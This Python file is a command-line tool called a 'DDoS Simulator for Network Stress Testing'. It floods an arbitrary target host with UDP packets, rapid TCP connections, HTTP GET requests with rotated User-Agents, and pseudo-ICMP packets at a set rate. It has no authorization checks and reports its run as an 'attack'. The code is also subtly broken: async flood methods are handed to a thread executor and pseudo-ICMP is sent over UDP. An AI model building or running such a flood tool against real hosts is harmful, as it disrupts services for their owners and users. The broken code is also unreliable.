import asyncio
import socket
import random
import time
import sys
import argparse
from dataclasses import dataclass
from typing import List, Dict

# --- Configuration & Constants ---

PROTOCOLS = ["UDP", "TCP", "HTTP", "ICMP", "ALL"]

# Common ports to target for realistic simulation
COMMON_PORTS = [80, 443, 8080, 53, 123, 22, 3389, 1433, 3306]

class DDoSSimulator:
    def __init__(self, target: str, duration: int = 30, intensity: int = 1000, 
                 protocol: str = "ALL", port: int = 80):
        self.target = self._resolve_target(target)
        self.port = port
        self.duration = duration
        self.intensity = intensity  # Packets per second
        self.protocol = protocol.upper()
        self.running = True
        self.stats = {"packets_sent": 0, "start_time": time.time()}
        
        # Resolve target IP for consistency in stats
        try:
            self.target_ip = socket.gethostbyname(self.target)
        except socket.gaierror:
            print(f"Error: Could not resolve {self.target}")
            sys.exit(1)
        
        print(f"[INIT] Target: {self.target_ip} (Port {self.port})")
        print(f"[INIT] Protocol: {self.protocol} | Intensity: {self.intensity} pps | Duration: {self.duration}s")

    def _resolve_target(self, target: str) -> str:
        return target

    def _get_random_port(self) -> int:
        return random.choice(COMMON_PORTS)

    async def _send_udp(self, sock: socket.socket, count: int):
        # UDP flood: High volume, low payload, random source ports
        for _ in range(count):
            data = b"\x00" * random.randint(16, 64)
            # Randomize destination port slightly to hit different services
            dest_port = self.port if random.random() > 0.1 else self._get_random_port()
            try:
                sock.sendto(data, (self.target_ip, dest_port))
                self.stats["packets_sent"] += 1
            except Exception:
                pass

    async def _send_tcp(self, sock: socket.socket, count: int):
        # TCP SYN flood simulation (simplified: opening and closing connections rapidly)
        # In a real kernel-level tool, this would use raw sockets. 
        # Here we simulate the connection churn.
        for _ in range(count):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.1)
                s.connect((self.target_ip, self.port))
                s.close()
                self.stats["packets_sent"] += 1
            except Exception:
                pass

    async def _send_http(self, sock: socket.socket, count: int):
        # HTTP Flood: GET requests with random User-Agents
        user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
            "curl/7.68.0",
            "python-requests/2.25.1"
        ]
        paths = ["/", "/login", "/api/v1/users", "/static/css/main.css", "/favicon.ico"]
        
        for _ in range(count):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.5)
                s.connect((self.target_ip, self.port))
                path = random.choice(paths)
                ua = random.choice(user_agents)
                request = f"GET {path} HTTP/1.1\r\nHost: {self.target_ip}\r\nUser-Agent: {ua}\r\nConnection: close\r\n\r\n"
                s.sendall(request.encode('utf-8'))
                # Read a bit of response to keep socket open briefly, then close
                try:
                    s.recv(1024)
                except:
                    pass
                s.close()
                self.stats["packets_sent"] += 1
            except Exception:
                pass

    async def _send_icmp(self, sock: socket.socket, count: int):
        # ICMP Ping Flood
        # Note: Requires raw socket permissions (sudo) for true flood, 
        # but we simulate with standard socket for portability.
        for _ in range(count):
            try:
                data = b"\x08\x00" + b"\x00" * 32
                sock.sendto(data, (self.target_ip, 0))
                self.stats["packets_sent"] += 1
            except Exception:
                pass

    async def run(self):
        loop = asyncio.get_event_loop()
        start_time = time.time()
        
        # Create specific sockets for each protocol if needed
        udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        icmp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM) # Simplified for non-raw
        
        print("[INFO] Attack started. Press Ctrl+C to abort.")
        
        try:
            while self.running and (time.time() - start_time) < self.duration:
                # Calculate packets to send this tick (approx 100ms tick)
                tick_packets = max(1, int(self.intensity * 0.1))
                
                # Determine which protocols to use
                protocols_to_run = []
                if self.protocol == "ALL":
                    protocols_to_run = ["UDP", "TCP", "HTTP", "ICMP"]
                else:
                    protocols_to_run = [self.protocol]
                
                # Distribute load evenly
                per_protocol = tick_packets // len(protocols_to_run)
                
                tasks = []
                for proto in protocols_to_run:
                    if proto == "UDP":
                        tasks.append(loop.run_in_executor(None, self._send_udp, udp_sock, per_protocol))
                    elif proto == "TCP":
                        tasks.append(loop.run_in_executor(None, self._send_tcp, None, per_protocol))
                    elif proto == "HTTP":
                        tasks.append(loop.run_in_executor(None, self._send_http, None, per_protocol))
                    elif proto == "ICMP":
                        tasks.append(loop.run_in_executor(None, self._send_icmp, icmp_sock, per_protocol))
                
                if tasks:
                    await asyncio.gather(*tasks)
                
                # Update Stats
                elapsed = time.time() - start_time
                current_pps = self.stats["packets_sent"] / elapsed if elapsed > 0 else 0
                print(f"\r[STATS] Time: {elapsed:.1f}s | Total Pkts: {self.stats['packets_sent']} | Current PPS: {current_pps:.0f}", end="")
                
                await asyncio.sleep(0.1) # 100ms tick

        except KeyboardInterrupt:
            print("\n[INFO] User interrupted.")
        finally:
            udp_sock.close()
            icmp_sock.close()
            elapsed = time.time() - start_time
            print(f"\n[INFO] Attack complete. Duration: {elapsed:.1f}s")
            print(f"[INFO] Total Packets Sent: {self.stats['packets_sent']}")
            print(f"[INFO] Average Throughput: {self.stats['packets_sent']/elapsed:.2f} pps")

def parse_args():
    parser = argparse.ArgumentParser(description="DDoS Simulator for Network Stress Testing")
    parser.add_argument("-t", "--target", required=True, help="Target IP or Domain")
    parser.add_argument("-p", "--port", type=int, default=80, help="Target Port (default: 80)")
    parser.add_argument("-d", "--duration", type=int, default=30, help="Duration in seconds (default: 30)")
    parser.add_argument("-i", "--intensity", type=int, default=1000, help="Packets Per Second (default: 1000)")
    parser.add_argument("-m", "--mode", choices=PROTOCOLS, default="ALL", help="Attack Mode (default: ALL)")
    return parser.parse_args()

if __name__ == "__main__":
    args = parse_args()
    sim = DDoSSimulator(
        target=args.target,
        duration=args.duration,
        intensity=args.intensity,
        protocol=args.mode,
        port=args.port
    )
    asyncio.run(sim.run())